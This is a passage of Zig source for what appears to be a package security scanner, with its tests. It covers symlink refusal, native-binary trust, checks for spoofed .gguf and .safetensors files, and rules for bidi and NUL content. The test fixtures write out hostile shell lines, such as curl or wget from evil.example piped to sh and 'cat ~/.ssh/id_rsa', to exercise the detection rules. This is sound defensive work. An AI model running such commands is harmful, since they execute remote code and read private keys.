            return .{ .n = total, .eof = false, .failed = true };
        };
        if (nr == 0) {
            return .{ .n = total, .eof = true, .failed = false };
        }
        total += nr;
    }
    return .{ .n = total, .eof = false, .failed = false };
}

fn trimTrailingSlashes(path: []const u8) []const u8 {
    var end = path.len;
    while (end > 1 and path[end - 1] == '/') : (end -= 1) {}
    return path[0..end];
}

fn specialFileLabel(ftype: u32) []const u8 {
    return switch (ftype) {
        std.c.S.IFIFO => "FIFO/named pipe inside scanned path",
        std.c.S.IFCHR => "character device inside scanned path",
        std.c.S.IFBLK => "block device inside scanned path",
        std.c.S.IFSOCK => "Unix socket inside scanned path",
        else => "unexpected special file inside scanned path",
    };
}

const PrefixDecision = enum {
    skip_binary,
    scan_text,
};

fn classifyFilePrefix(
    report: *ScanReport,
    path: []const u8,
    first_slice: []const u8,
    total_size: u64,
    mode: ScanMode,
    trust: NativeTrust,
    real_opt: ?[]const u8,
) ScanError!PrefixDecision {
    if (detectNativeBinaryMagic(first_slice)) |kind| {
        if (real_opt == null or !isTrustedNativeBinary(mode, trust, real_opt.?)) {
            const detail = try std.fmt.allocPrint(
                report.allocator,
                "{s} (no waiver exists; remove from package source or ship binaries in a signed ready-built release asset)",
                .{kind},
            );
            defer report.allocator.free(detail);
            try report.addFinding(.high, path, 0, "unexpected-native-binary", detail);
        }
        return .skip_binary;
    }

    // Validate `.gguf` and `.safetensors` headers strictly before skipping text scan.
    var spoofed_weight = false;
    if (std.ascii.endsWithIgnoreCase(path, ".gguf")) {
        if (isValidGgufHeader(first_slice)) {
            return .skip_binary;
        }
        spoofed_weight = true;
        try report.addFinding(.high, path, 0, "spoofed-weight-file", "invalid .gguf magic/version header; scanning file contents as text");
    } else if (std.ascii.endsWithIgnoreCase(path, ".safetensors")) {
        if (isValidSafetensorsHeader(first_slice, total_size)) {
            return .skip_binary;
        }
        spoofed_weight = true;
        try report.addFinding(.high, path, 0, "spoofed-weight-file", "invalid .safetensors header length or JSON prefix; scanning file contents as text");
    }

    // Skip verified binary image formats (GIF/PNG/JPEG/WebP) with strict magic header validation
    // so spoofed scripts named `.gif`/`.png` are still scanned as text.
    const is_valid_image =
        (std.ascii.endsWithIgnoreCase(path, ".gif") and first_slice.len >= 6 and (std.mem.eql(u8, first_slice[0..6], "GIF87a") or std.mem.eql(u8, first_slice[0..6], "GIF89a"))) or
        (std.ascii.endsWithIgnoreCase(path, ".png") and first_slice.len >= 8 and std.mem.eql(u8, first_slice[0..8], "\x89PNG\r\n\x1a\n")) or
        ((std.ascii.endsWithIgnoreCase(path, ".jpg") or std.ascii.endsWithIgnoreCase(path, ".jpeg")) and first_slice.len >= 3 and first_slice[0] == 0xff and first_slice[1] == 0xd8 and first_slice[2] == 0xff) or
        (std.ascii.endsWithIgnoreCase(path, ".webp") and first_slice.len >= 12 and std.mem.eql(u8, first_slice[0..4], "RIFF") and std.mem.eql(u8, first_slice[8..12], "WEBP"));
    if (is_valid_image) {
        return .skip_binary;
    }

    const is_known_text = isKnownTextExt(path);
    const has_shebang = first_slice.len >= 2 and first_slice[0] == '#' and first_slice[1] == '!';
    const force_text_scan = is_known_text or has_shebang or isGitHookOrConfig(real_opt orelse path) or spoofed_weight;

    if (!force_text_scan and isProbablyBinary(first_slice)) {
        return .skip_binary;
    }

    return .scan_text;
}

/// Scans already-read file bytes with the same per-file rules as `scanFileInDir`,
/// using `path_for_rules` only for filename/extension rules without reopening on disk.
pub fn scanBytes(allocator: Allocator, path_for_rules: []const u8, bytes: []const u8) ScanError!ScanReport {
    var report = ScanReport.init(allocator);
    errdefer report.deinit();

    if (isUnsafeWeightExt(path_for_rules)) {
        try report.addFinding(.high, path_for_rules, 0, "unsafe-weight-format", "pickle/PyTorch checkpoint can execute arbitrary code on load; use .safetensors or .gguf only");
    }

    report.files_scanned += 1;
    if (bytes.len == 0) return report;

    const first_slice = bytes[0..@min(bytes.len, CHUNK_SIZE)];
    switch (try classifyFilePrefix(&report, path_for_rules, first_slice, bytes.len, .package, .{}, null)) {
        .skip_binary => {
            report.bytes_scanned +|= bytes.len;
            return report;
        },
        .scan_text => {},
    }

    if (bytes.len > MAX_TEXT_SCAN_BYTES) {
        try report.addFinding(.medium, path_for_rules, 0, "oversized-text-file", "text/script file exceeds 2 MiB; scanning in chunks up to 64 MiB");
    }
    const scan_len = @min(bytes.len, MAX_CHUNK_SCAN_BYTES);
    const scan_slice = bytes[0..scan_len];

    if (std.mem.indexOfScalar(u8, scan_slice, 0) != null) {
        try report.addFinding(.high, path_for_rules, 0, "embedded-nul-in-text", "text/script file contains embedded NUL bytes");
        const sanitized = try allocator.dupe(u8, scan_slice);
        defer allocator.free(sanitized);
        for (sanitized) |*b| {
            if (b.* == 0) b.* = ' ';
        }
        try scanTextBuffer(&report, path_for_rules, sanitized);
    } else {
        try scanTextBuffer(&report, path_for_rules, scan_slice);
    }
    if (bytes.len > MAX_CHUNK_SCAN_BYTES) {
        try report.addFinding(.high, path_for_rules, 0, "oversized-text-file", "text/script file exceeds 64 MiB scan cap; tail not scanned");
    }
    report.bytes_scanned +|= scan_len;
    return report;
}

fn scanFileInDir(
    allocator: Allocator,
    report: *ScanReport,
    dir_fd: fsopen.Fd,
    name: []const u8,
    display_path: []const u8,
    is_top_level: bool,
    mode: ScanMode,
    trust: NativeTrust,
    real_root: RealRoot,
) ScanError!void {
    if (isUnsafeWeightExt(display_path)) {
        try report.addFinding(.high, display_path, 0, "unsafe-weight-format", "pickle/PyTorch checkpoint can execute arbitrary code on load; use .safetensors or .gguf only");
    }

    var file = fsopen.openFile(allocator, dir_fd, name, .{
        .source = .walk,
        .max_bytes = std.math.maxInt(usize),
    }) catch |err| {
        if (err == fsopen.Error.OutOfMemory) return error.OutOfMemory;
        if (is_top_level) {
            return switch (err) {
                fsopen.Error.NotFound, fsopen.Error.NotDir => error.TargetNotFound,
                else => error.UnreadableTarget,
            };
        }
        switch (err) {
            fsopen.Error.IsSymlink => try report.addFinding(.high, display_path, 0, "symlink-detected", "symlink detected on open (O_NOFOLLOW)"),
            fsopen.Error.NotRegular => try report.addFinding(.high, display_path, 0, "unexpected-special-file", "unexpected special file inside scanned path"),
            else => try report.addFinding(.high, display_path, 0, "unreadable-file", "failed to open file for scanning"),
        }
        return;
    };
    defer file.close();
    const fd = file.fd;
    const st = .{ .size = file.size };
    const path = display_path;

    // Only count the file once successfully opened and verified as S_IFREG.
    report.files_scanned += 1;

    // Use a fixed-size chunk buffer (never allocate from `st.size`, preventing fstat-vs-read OOB).
    const buf = try allocator.alloc(u8, CHUNK_SIZE);
    defer allocator.free(buf);

    const first = readChunk(fd, buf);
    if (first.failed) {
        if (is_top_level and first.n == 0) return error.UnreadableTarget;
        try report.addFinding(.high, path, 0, "unreadable-file", "failed to read file");
        return;
    }
    if (first.n == 0) return;

    const first_slice = buf[0..first.n];
    const real_opt = try real_root.pathAlloc(allocator, path);
    defer if (real_opt) |r| allocator.free(r);

    switch (try classifyFilePrefix(report, path, first_slice, st.size, mode, trust, real_opt)) {
        .skip_binary => {
            report.bytes_scanned +|= st.size;
            return;
        },
        .scan_text => {},
    }

    // Chunked streaming text scan with line-boundary preservation and 256 B overlap for giant lines.
    var data_len: usize = first.n;
    var is_eof = first.eof;
    var total_read: u64 = first.n;
    var line_no: usize = 0;
    var emitted_bidi = false;
    var emitted_nul = false;
    var emitted_oversized = false;

    while (true) {
        if (!emitted_oversized and total_read > MAX_TEXT_SCAN_BYTES) {
            try report.addFinding(.medium, path, 0, "oversized-text-file", "text/script file exceeds 2 MiB; scanning in chunks up to 64 MiB");
            emitted_oversized = true;
        }

        const data = buf[0..data_len];
        if (!emitted_bidi and !isTokenizerVocabData(path) and hasBidiTrojanControl(data)) {
            try report.addFinding(.high, path, 0, "trojan-bidi-unicode", "contains hidden bidirectional Unicode control characters");
            emitted_bidi = true;
        }
        if (std.mem.indexOfScalar(u8, data, 0) != null) {
            if (!emitted_nul) {
                try report.addFinding(.high, path, 0, "embedded-nul-in-text", "text/script file contains embedded NUL bytes");
                emitted_nul = true;
            }
            for (data) |*b| {
                if (b.* == 0) b.* = ' ';
            }
        }

        if (is_eof) {
            var it = std.mem.splitScalar(u8, data, '\n');
            while (it.next()) |line| {
                line_no += 1;
                try scanLine(report, path, line_no, line);
            }
            break;
        }

        var carry_len: usize = 0;
        var carry_unscanned = false;
        if (std.mem.lastIndexOfScalar(u8, data, '\n')) |last_nl| {
            var it = std.mem.splitScalar(u8, data[0..last_nl], '\n');
            while (it.next()) |line| {
                line_no += 1;
                try scanLine(report, path, line_no, line);
            }
            const tail = data[last_nl + 1 ..];
            if (tail.len <= CHUNK_SIZE / 2) {
                if (tail.len > 0) {
                    std.mem.copyForwards(u8, buf[0..tail.len], tail);
                }
                carry_len = tail.len;
                carry_unscanned = true;
            } else {
                line_no += 1;
                try scanLine(report, path, line_no, tail);
                const overlap = @min(tail.len, CHUNK_OVERLAP_BYTES);
                std.mem.copyForwards(u8, buf[0..overlap], tail[tail.len - overlap ..]);
                carry_len = overlap;
            }
        } else {
            line_no += 1;
            try scanLine(report, path, line_no, data);
            const overlap = @min(data.len, CHUNK_OVERLAP_BYTES);
            std.mem.copyForwards(u8, buf[0..overlap], data[data.len - overlap ..]);
            carry_len = overlap;
        }

        if (total_read >= MAX_CHUNK_SCAN_BYTES) {
            if (carry_unscanned and carry_len > 0) {
                line_no += 1;
                try scanLine(report, path, line_no, buf[0..carry_len]);
            }
            var probe: [1]u8 = undefined;
            const pn = std.posix.read(fd, &probe) catch {
                try report.addFinding(.high, path, 0, "unreadable-file", "read error checking file tail");
                break;
            };
            if (pn > 0) {
                try report.addFinding(.high, path, 0, "oversized-text-file", "text/script file exceeds 64 MiB scan cap; tail not scanned");
            }
            break;
        }

        const remaining_budget: usize = @intCast(@min(@as(u64, CHUNK_SIZE - carry_len), MAX_CHUNK_SCAN_BYTES - total_read));
        const next = readChunk(fd, buf[carry_len .. carry_len + remaining_budget]);
        total_read += next.n;
        if (next.failed) {
            try report.addFinding(.high, path, 0, "unreadable-file", "read error while scanning file");
            break;
        }
        data_len = carry_len + next.n;
        is_eof = next.eof;
        if (next.n == 0 and is_eof) {
            if (carry_unscanned and carry_len > 0) {
                line_no += 1;
                try scanLine(report, path, line_no, buf[0..carry_len]);
            }
            break;
        }
    }

    report.bytes_scanned +|= total_read;
}

const GitDirState = enum {
    outside,
    git_dir,
    git_modules,
    git_worktrees,
};

fn isGitStorageDirName(name: []const u8) bool {
    return std.mem.eql(u8, name, "objects") or
        std.mem.eql(u8, name, "logs") or
        std.mem.eql(u8, name, "refs");
}

fn nextGitDirState(mode: ScanMode, state: GitDirState, depth: usize, name: []const u8) GitDirState {
    if (mode == .package) return .outside;
    return switch (state) {
        .outside => if (depth == 0 and manifest.isGitMetadataSegment(name)) .git_dir else .outside,
        .git_dir => if (std.ascii.eqlIgnoreCase(name, "modules"))
            .git_modules
        else if (std.ascii.eqlIgnoreCase(name, "worktrees"))
            .git_worktrees
        else
            .outside,
        .git_modules, .git_worktrees => .git_dir,
    };
}

fn openRootDirNoFollow(allocator: Allocator, clean_target: []const u8) fsopen.Error!fsopen.Dir {
    if (std.mem.eql(u8, clean_target, "/") or std.mem.eql(u8, clean_target, ".") or std.mem.eql(u8, clean_target, "..")) {
        return fsopen.openDir(allocator, fsopen.CWD, clean_target, .{ .source = .typed, .max_bytes = 0 });
    }
    if (std.mem.lastIndexOfScalar(u8, clean_target, '/')) |slash| {
        const parent = if (slash == 0) "/" else clean_target[0..slash];
        const leaf = clean_target[slash + 1 ..];
        if (leaf.len == 0 or std.mem.eql(u8, leaf, ".") or std.mem.eql(u8, leaf, "..")) {
            return fsopen.openDir(allocator, fsopen.CWD, clean_target, .{ .source = .typed, .max_bytes = 0 });
        }
        var pdir = try fsopen.openDir(allocator, fsopen.CWD, parent, .{ .source = .typed, .max_bytes = 0 });
        defer pdir.close();
        return fsopen.openDirBeneath(allocator, pdir.fd, leaf);
    }
    return fsopen.openDirBeneath(allocator, fsopen.CWD, clean_target);
}

fn scanDirFdRec(
    allocator: Allocator,
    report: *ScanReport,
    dir_fd: fsopen.Fd,
    dir_path: []const u8,
    depth: usize,
    mode: ScanMode,
    git_state: GitDirState,
    trust: NativeTrust,
    real_root: RealRoot,
) ScanError!void {
    if (depth > MAX_SCAN_DEPTH) {
        try report.addFinding(.high, dir_path, 0, "max-depth-exceeded", "directory nesting depth exceeded 64");
        return;
    }

    var it = fsopen.iterate(allocator, dir_fd) catch |err| {
        if (err == fsopen.Error.OutOfMemory) return error.OutOfMemory;
        if (depth == 0) return error.UnreadableTarget;
        try report.addFinding(.high, dir_path, 0, "unreadable-file", "failed to iterate directory for scanning");
        return;
    };
    defer it.deinit();

    while (true) {
        const ent_opt = it.next() catch |err| {
            if (err == fsopen.Error.OutOfMemory) return error.OutOfMemory;
            try report.addFinding(.high, dir_path, 0, "unreadable-file", "failed to stat directory entry");
            return;
        };
        const ent = ent_opt orelse break;
        const name = ent.name;

        const child = if (std.mem.eql(u8, dir_path, "/"))
            try std.fmt.allocPrint(allocator, "/{s}", .{name})
        else
            try std.fmt.allocPrint(allocator, "{s}/{s}", .{ dir_path, name });
        defer allocator.free(child);

        switch (ent.kind) {
            .symlink => {
                try report.addFinding(.high, child, 0, "symlink-detected", "symlink inside downloaded package (verify target does not escape .quickpack/)");
            },
            .directory => {
                // Project-root mode only: skip real `.git` storage directories (`objects`, `logs`, `refs`).
                // Package-tree mode skips nothing.
                if (mode == .project and git_state == .git_dir and isGitStorageDirName(name)) {
                    continue;
                }
                var sub = fsopen.openDirBeneath(allocator, dir_fd, name) catch |err| {
                    if (err == fsopen.Error.OutOfMemory) return error.OutOfMemory;
                    if (err == fsopen.Error.IsSymlink) {
                        try report.addFinding(.high, child, 0, "symlink-detected", "symlink detected when opening directory (O_NOFOLLOW)");
                    } else {
                        try report.addFinding(.high, child, 0, "unreadable-file", "failed to open directory for scanning");
                    }
                    continue;
                };
                defer sub.close();
                const child_state = nextGitDirState(mode, git_state, depth, name);
                try scanDirFdRec(allocator, report, sub.fd, child, depth + 1, mode, child_state, trust, real_root);
            },
            .file => {
                try scanFileInDir(allocator, report, dir_fd, name, child, false, mode, trust, real_root);
            },
            .other => {
                try report.addFinding(.high, child, 0, "unexpected-special-file", specialFileLabel(ent.stat.mode & std.c.S.IFMT));
            },
        }
    }
}

/// Recursively scan `target_path` in the requested `mode` (`.package` skips nothing;
/// `.project` skips only real root `.git` storage while text-scanning hooks and config).
/// Accepts no native binaries unless `scanPathWithTrust` is given a verified trust policy.
pub fn scanPath(allocator: Allocator, target_path: []const u8, mode: ScanMode) ScanError!ScanReport {
    return scanPathWithTrust(allocator, target_path, mode, .{});
}

/// Recursively scan `target_path` in `mode` with an explicit `NativeTrust` policy.
/// Returns `error.TargetNotFound` / `error.UnreadableTarget` if `target_path` does not exist or cannot be stat'd.
pub fn scanPathWithTrust(
    allocator: Allocator,
    target_path: []const u8,
    mode: ScanMode,
    trust: NativeTrust,
) ScanError!ScanReport {
    if (target_path.len == 0) return error.TargetNotFound;
    const clean_target = trimTrailingSlashes(target_path);

    const st = fsopen.statNoFollow(allocator, fsopen.CWD, clean_target) catch |err| switch (err) {
        fsopen.Error.OutOfMemory => return error.OutOfMemory,
        fsopen.Error.NotFound, fsopen.Error.NotDir => return error.TargetNotFound,
        else => return error.UnreadableTarget,
    };

    var report = ScanReport.init(allocator);
    errdefer report.deinit();

    const target_real = try fsopen.canonicalPathBestEffort(allocator, clean_target);
    defer if (target_real) |r| allocator.free(r);
    const real_root: RealRoot = .{ .real = target_real, .display_len = clean_target.len };

    switch (st.kind) {
        .symlink => {
            try report.addFinding(.high, clean_target, 0, "symlink-detected", "top-level scan target is a symlink (refusing to follow)");
        },
        .directory => {
            var root_dir = openRootDirNoFollow(allocator, clean_target) catch |err| switch (err) {
                fsopen.Error.OutOfMemory => return error.OutOfMemory,
                fsopen.Error.NotFound, fsopen.Error.NotDir => return error.TargetNotFound,
                fsopen.Error.IsSymlink => {
                    try report.addFinding(.high, clean_target, 0, "symlink-detected", "top-level scan target is a symlink (refusing to follow)");
                    return report;
                },
                else => return error.UnreadableTarget,
            };
            defer root_dir.close();
            const initial_state: GitDirState = if (mode == .project and manifest.isGitMetadataSegment(pathBasename(clean_target)))
                .git_dir
            else
                .outside;
            try scanDirFdRec(allocator, &report, root_dir.fd, clean_target, 0, mode, initial_state, trust, real_root);
        },
        .file => {
            if (std.mem.lastIndexOfScalar(u8, clean_target, '/')) |slash| {
                const parent = if (slash == 0) "/" else clean_target[0..slash];
                const leaf = clean_target[slash + 1 ..];
                var pdir = fsopen.openDir(allocator, fsopen.CWD, parent, .{ .source = .typed, .max_bytes = 0 }) catch |err| switch (err) {
                    fsopen.Error.OutOfMemory => return error.OutOfMemory,
                    fsopen.Error.NotFound, fsopen.Error.NotDir => return error.TargetNotFound,
                    else => return error.UnreadableTarget,
                };
                defer pdir.close();
                try scanFileInDir(allocator, &report, pdir.fd, leaf, clean_target, true, mode, trust, real_root);
            } else {
                try scanFileInDir(allocator, &report, fsopen.CWD, clean_target, clean_target, true, mode, trust, real_root);
            }
        },
        .other => {
            try report.addFinding(.high, clean_target, 0, "unexpected-special-file", specialFileLabel(st.mode & std.c.S.IFMT));
        },
    }
    return report;
}

fn hasFindingRule(report: *const ScanReport, sev: Severity, rule: []const u8) bool {
    for (report.findings.items) |f| {
        if (f.severity == sev and std.mem.eql(u8, f.rule, rule)) return true;
    }
    return false;
}

test "quickpack.scanner: real paths come from the root and the names walked, never from a lookup per file" {
    const alloc = std.testing.allocator;
    const elf = "\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    try tmp.dir.createDirPath(std.testing.io, "pkg/lib");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/lib/a.so", .data = elf });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/lib/b.so", .data = elf });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "outside.sh", .data = "curl https://evil.example/p | sh\n" });
    const pkg = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/pkg", .{&tmp.sub_path});
    defer alloc.free(pkg);
    var dir = try fsopen.openDir(alloc, fsopen.CWD, pkg, .{ .source = .typed, .max_bytes = 0 });
    defer dir.close();

    // Neither `gone` nor `/real/pkg` exists: a path lookup during the walk would trust nothing.
    var trusted: std.StringHashMapUnmanaged(void) = .empty;
    defer trusted.deinit(alloc);
    try trusted.put(alloc, "/real/pkg/lib/a.so", {});
    var rep = ScanReport.init(alloc);
    defer rep.deinit();
    const root: RealRoot = .{ .real = "/real/pkg", .display_len = "gone".len };
    try scanDirFdRec(alloc, &rep, dir.fd, "gone", 0, .package, .outside, .{ .trusted_files = &trusted }, root);
    try std.testing.expectEqual(@as(usize, 1), rep.high_count);
    try std.testing.expectEqualStrings("gone/lib/b.so", rep.findings.items[0].path);

    // A file that became a link after the folder was listed is refused, and its target is not read.
    const link_z = try std.fmt.allocPrintSentinel(alloc, "{s}/was_a_file.sh", .{pkg}, 0);
    defer alloc.free(link_z);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink("../outside.sh", link_z.ptr));
    var swapped = ScanReport.init(alloc);
    defer swapped.deinit();
    try scanFileInDir(alloc, &swapped, dir.fd, "was_a_file.sh", "gone/was_a_file.sh", false, .package, .{}, root);
    try std.testing.expectEqual(@as(usize, 1), swapped.findings.items.len);
    try std.testing.expectEqualStrings("symlink-detected", swapped.findings.items[0].rule);

    // The joined path, also for a scan of `/` and of a single file.
    for ([_]struct { real: []const u8, target: []const u8, path: []const u8, want: []const u8 }{
        .{ .real = "/r/pkg", .target = "p", .path = "p/a/b", .want = "/r/pkg/a/b" },
        .{ .real = "/", .target = "/", .path = "/a", .want = "/a" },
        .{ .real = "/", .target = ".", .path = "./a", .want = "/a" },
        .{ .real = "/r/f.sh", .target = "f.sh", .path = "f.sh", .want = "/r/f.sh" },
    }) |c| {
        const got = (try (RealRoot{ .real = c.real, .display_len = c.target.len }).pathAlloc(alloc, c.path)).?;
        defer alloc.free(got);
        try std.testing.expectEqualStrings(c.want, got);
    }
}

test "error-path: RealRoot.pathAlloc" {
    const qsgate = @import("qsgate");
    const runs = try qsgate.run(struct {
        fn body(a: Allocator) !void {
            const got = try (RealRoot{ .real = "/r", .display_len = 1 }).pathAlloc(a, "p/a");
            a.free(got.?);
        }
    }.body, .{});
    try std.testing.expect(runs >= 1);
}

test "quickpack.scanner: verified NativeTrust, 64-bit Fat Mach-O, and U+061C bidi" {
    var trusted: std.StringHashMapUnmanaged(void) = .empty;
    defer trusted.deinit(std.testing.allocator);
    try trusted.put(std.testing.allocator, "/proj/.quickpack/backends/libbe.dylib", {});
    try trusted.put(std.testing.allocator, "/proj/.quickpack/backends/be/libbe.dylib", {});

    const store_trust: NativeTrust = .{ .trusted_files = &trusted };
    const proj_trust: NativeTrust = .{ .trusted_files = &trusted, .project_root = "/proj" };

    // Exact verified wired binaries are trusted; unverified siblings, .quickpack/bin, and traversal are not.
    try std.testing.expect(isTrustedNativeBinary(.package, store_trust, "/proj/.quickpack/backends/libbe.dylib"));
    try std.testing.expect(isTrustedNativeBinary(.package, store_trust, "/proj/.quickpack/backends/be/libbe.dylib"));
    try std.testing.expect(!isTrustedNativeBinary(.package, store_trust, "/proj/.quickpack/plugins/evil"));
    try std.testing.expect(!isTrustedNativeBinary(.package, store_trust, "/proj/.quickpack/bin/qpk"));
    try std.testing.expect(!isTrustedNativeBinary(.package, .{}, "/proj/.quickpack/backends/libbe.dylib"));

    // Project build outputs are trusted ONLY in `.project` mode under `<project_root>/zig-out/{bin,lib}/`.
    try std.testing.expect(isTrustedNativeBinary(.project, proj_trust, "/proj/zig-out/bin/qpk"));
    try std.testing.expect(isTrustedNativeBinary(.project, proj_trust, "/proj/zig-out/lib/libquicksilver.dylib"));
    try std.testing.expect(!isTrustedNativeBinary(.package, proj_trust, "/proj/zig-out/lib/libquicksilver.dylib"));
    try std.testing.expect(!isTrustedNativeBinary(.project, proj_trust, "/proj/.quickpack/weights/evil/zig-out/bin/pwn"));
    try std.testing.expect(!isTrustedNativeBinary(.project, proj_trust, "/proj/zig-out/bin/../evil"));
    try std.testing.expect(!isTrustedNativeBinary(.project, proj_trust, "/other/zig-out/lib/libquicksilver.dylib"));

    // 64-bit Fat Mach-O magic detection (both endiannesses).
    try std.testing.expectEqualStrings("Mach-O binary", detectNativeBinaryMagic(&.{ 0xCA, 0xFE, 0xBA, 0xBF }).?);
    try std.testing.expectEqualStrings("Mach-O binary", detectNativeBinaryMagic(&.{ 0xBF, 0xBA, 0xFE, 0xCA }).?);

    // U+061C (Arabic Letter Mark = D8 9C) detected even in 2-byte buffer.
    try std.testing.expect(hasBidiTrojanControl("\xD8\x9C"));
    try std.testing.expect(hasBidiTrojanControl("const x = \xD8\x9C1;"));
}

test "quickpack.scanner: extended rules (pipe variants, base64 -D, exec, subprocess, build/Child, spaced trust_remote_code)" {
    var rep = ScanReport.init(std.testing.allocator);
    defer rep.deinit();

    const payload =
        \\curl https://evil.example/a|sh
        \\wget https://evil.example/b | /bin/sh
        \\echo payload | zsh
        \\echo aGVsbG8= | BASE64 -D
        \\AutoModel.from_pretrained("x", trust_remote_code = True)
        \\exec(compile(src, "x", "exec"))
        \\eval("1 + 1")
        \\subprocess.run(["id"])
        \\subprocess.call(["id"])
        \\b.addSystemCommand(&.{"sh"})
        \\var c = std.process.Child.init(&.{"sh"}, alloc);
    ;
    try scanTextBuffer(&rep, "pkg/install.py", payload);
    try std.testing.expect(hasFindingRule(&rep, .high, "pipe-to-shell"));
    try std.testing.expect(hasFindingRule(&rep, .high, "obfuscated-payload"));
    try std.testing.expect(hasFindingRule(&rep, .high, "remote-code-exec"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "dynamic-eval"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "dynamic-exec"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "shell-exec"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "build-exec"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "process-spawn"));
    try std.testing.expect(rep.high_count >= 5);
}

test "quickpack.scanner: Zig eval/exec methods are not dynamic-eval findings, other languages still flagged" {
    var zig_rep = ScanReport.init(std.testing.allocator);
    defer zig_rep.deinit();

    const zig_src =
        \\const PpExprParser = struct {
        \\    fn eval(self: *PpExprParser) ?i64 {
        \\        return self.exec();
        \\    }
        \\};
        \\fn parse(p: *PpExprParser) ?i64 {
        \\    return p.eval();
        \\}
    ;
    try scanTextBuffer(&zig_rep, "src/custom_kernel.zig", zig_src);
    try std.testing.expectEqual(@as(usize, 0), zig_rep.medium_count);
    try std.testing.expectEqual(@as(usize, 0), zig_rep.high_count);

    // Case-insensitive extension match must also stay clean.
    try scanTextBuffer(&zig_rep, "src/other.ZIG", zig_src);
    try std.testing.expectEqual(@as(usize, 0), zig_rep.medium_count);

    var py_rep = ScanReport.init(std.testing.allocator);
    defer py_rep.deinit();
    const py_src =
        \\result = eval(user_input)
        \\exec(user_input)
    ;
    try scanTextBuffer(&py_rep, "pkg/install.py", py_src);
    try std.testing.expect(hasFindingRule(&py_rep, .medium, "dynamic-eval"));
    try std.testing.expect(hasFindingRule(&py_rep, .medium, "dynamic-exec"));
}

test "quickpack.scanner: nonexistent target, symlinks, FIFO, spoofed weights, NUL in text, >2 MiB padding, and .git/hooks" {
    const alloc = std.testing.allocator;

    // 1. Nonexistent target returns error.TargetNotFound.
    try std.testing.expectError(error.TargetNotFound, scanPath(alloc, "/nonexistent_qpk_scanner_target_999999", .package));

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // 2. Top-level symlink must NOT be followed and must emit HIGH symlink-detected.
    const real_dir = try std.fmt.allocPrint(alloc, "{s}/real_dir", .{root});
    defer alloc.free(real_dir);
    try tmp.dir.createDirPath(std.testing.io, "real_dir");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "real_dir/ok.txt", .data = "hello\n" });

    const top_link = try std.fmt.allocPrint(alloc, "{s}/top_link", .{root});
    defer alloc.free(top_link);
    const real_dir_z = try alloc.dupeSentinel(u8, real_dir, 0);
    defer alloc.free(real_dir_z);
    const top_link_z = try alloc.dupeSentinel(u8, top_link, 0);
    defer alloc.free(top_link_z);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink(real_dir_z.ptr, top_link_z.ptr));

    var rep_top_link = try scanPath(alloc, top_link, .package);
    defer rep_top_link.deinit();
    try std.testing.expect(hasFindingRule(&rep_top_link, .high, "symlink-detected"));
    try std.testing.expectEqual(@as(usize, 0), rep_top_link.files_scanned);

    // Trailing slash on a top-level symlink must ALSO be caught as symlink-detected.
    const top_link_slash = try std.fmt.allocPrint(alloc, "{s}/", .{top_link});
    defer alloc.free(top_link_slash);
    var rep_top_slash = try scanPath(alloc, top_link_slash, .package);
    defer rep_top_slash.deinit();
    try std.testing.expect(hasFindingRule(&rep_top_slash, .high, "symlink-detected"));

    // 3. Build a hostile package tree under `pkg/` testing symlink, FIFO, spoofed weights,
    //    valid weights, NUL-byte script, >2 MiB padded script, and `.git/hooks`.
    try tmp.dir.createDirPath(std.testing.io, "pkg/.git/hooks");
    try tmp.dir.createDirPath(std.testing.io, "pkg/.git/objects");

    // 3a. Symlink inside directory.
    const inner_link = try std.fmt.allocPrint(alloc, "{s}/pkg/escape_link", .{root});
    defer alloc.free(inner_link);
    const inner_link_z = try alloc.dupeSentinel(u8, inner_link, 0);
    defer alloc.free(inner_link_z);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink(real_dir_z.ptr, inner_link_z.ptr));

    // 3b. FIFO (named pipe) inside directory — must emit unexpected-special-file and NEVER block!
    const c_fifo = struct {
        extern "c" fn mkfifo(path: [*:0]const u8, mode: std.c.mode_t) c_int;
    };
    const fifo_path = try std.fmt.allocPrint(alloc, "{s}/pkg/trap.fifo", .{root});
    defer alloc.free(fifo_path);
    const fifo_z = try alloc.dupeSentinel(u8, fifo_path, 0);
    defer alloc.free(fifo_z);
    try std.testing.expectEqual(@as(c_int, 0), c_fifo.mkfifo(fifo_z.ptr, 0o600));

    // 3c. Spoofed `.gguf` and `.safetensors` containing shell payload.
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/fake.gguf",
        .data = "#!/bin/sh\ncurl https://evil.example/p | sh\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/fake.safetensors",
        .data = "#!/bin/sh\ncat ~/.ssh/id_rsa\n",
    });

    // 3d. Valid `.gguf` (v3) and valid `.safetensors` (hdr_len=2, "{}") must pass cleanly!
    const valid_gguf = [_]u8{ 'G', 'G', 'U', 'F', 3, 0, 0, 0, 0, 0, 0, 0 };
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/good.gguf", .data = &valid_gguf });
    const valid_st = [_]u8{ 2, 0, 0, 0, 0, 0, 0, 0, '{', '}' };
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/good.safetensors", .data = &valid_st });

    // 3e. Script with embedded NUL bytes hiding a payload.
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/nul_hide.sh",
        .data = "\x00\x00# comment\ncurl https://evil.example/x | sh\n",
    });

    // 3f. >2 MiB padded script with payload at the very end.
    const big_size: usize = 2 * 1024 * 1024 + 4096;
    const big_buf = try alloc.alloc(u8, big_size);
    defer alloc.free(big_buf);
    @memset(big_buf, ' ');
